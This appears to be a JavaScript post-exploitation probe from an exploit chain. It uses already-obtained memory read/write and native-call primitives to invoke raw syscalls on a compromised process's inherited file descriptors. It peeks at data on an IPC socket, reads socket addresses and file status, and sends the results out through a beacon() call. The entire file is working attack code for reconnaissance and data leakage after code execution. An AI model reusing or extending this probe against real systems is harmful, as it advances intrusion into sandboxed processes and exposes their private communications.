// probe274 — identify the inherited fds and peek at the IPC socket (fd 3).
// Non-destructive: recv(MSG_PEEK) does not consume, getsockname/getpeername,
// fstat, FIONREAD. No writes to the IPC yet.
const P274_IPC = 3;
const P274_OTHER = [4, 7];
const P274_MSG_PEEK = 2;
const P274_FIONREAD = 0x4004667f;

globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;

let P274_buf = 0, P274_addr = 0, P274_addr2 = 0, P274_len = 0, P274_len2 = 0;
let P274_st = [], P274_n = 0;

function poc_prepare() {
  P274_buf = malloc(0x100);
  P274_addr = malloc(0x80);
  P274_addr2 = malloc(0x80);
  P274_len = malloc(8);
  P274_len2 = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(P274_buf + i, 0);
  for (let i = 0; i < 0x80; i++) { write8(P274_addr + i, 0); write8(P274_addr2 + i, 0); }
  write32(P274_len, 0x80); write32(P274_len + 4, 0);
  write32(P274_len2, 0x80); write32(P274_len2 + 4, 0);
  P274_st = [malloc(0x80), malloc(0x80), malloc(0x80)];
  for (const p of P274_st) for (let i = 0; i < 0x80; i++) write8(p + i, 0);
  P274_n = malloc(8);
  write32(P274_n, 0); write32(P274_n + 4, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const calls = [
    { rax: 29, address: t.syscall_wrapper, args: [P274_IPC, P274_buf, 0x100, P274_MSG_PEEK, 0, 0], tag: 'peek' },
    { rax: 32, address: t.syscall_wrapper, args: [P274_IPC, P274_addr, P274_len], tag: 'sockname' },
    { rax: 31, address: t.syscall_wrapper, args: [P274_IPC, P274_addr2, P274_len2], tag: 'peername' },
    { rax: 189, address: t.syscall_wrapper, args: [P274_IPC, P274_st[0]], tag: 'st3' },
    { rax: 189, address: t.syscall_wrapper, args: [P274_OTHER[0], P274_st[1]], tag: 'st4' },
    { rax: 189, address: t.syscall_wrapper, args: [P274_OTHER[1], P274_st[2]], tag: 'st7' },
    { rax: 54, address: t.syscall_wrapper, args: [P274_OTHER[0], P274_FIONREAD, P274_n], tag: 'fr4' },
    { rax: 54, address: t.syscall_wrapper, args: [P274_OTHER[1], P274_FIONREAD, P274_n], tag: 'fr7' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const hex = (addr, off, n) => {
    let s = '';
    for (let i = 0; i < n; i++) s += ('0' + stage_view.getUint8(addr - base + off + i).toString(16)).slice(-2);
    return s;
  };
  const peek = g(1);
  const sn = g(2), pn = g(3);
  const st3 = g(4), st4 = g(5), st7 = g(6);
  const fr4 = g(7), fr7 = g(8);
  const nval = stage_view.getUint32(P274_n - base, true) | 0;
  beacon('P274', `peek=${peek}|data=${hex(P274_buf, 0, Math.min(0x40, peek > 0 ? peek : 0))}|sn=${sn}|sa=${hex(P274_addr, 0, 0x10)}|pn=${pn}|pa=${hex(P274_addr2, 0, 0x10)}|st3=${st3}|st4=${st4}|st7=${st7}|fr4=${fr4}|fr7=${fr7}|n=${nval}`);
}
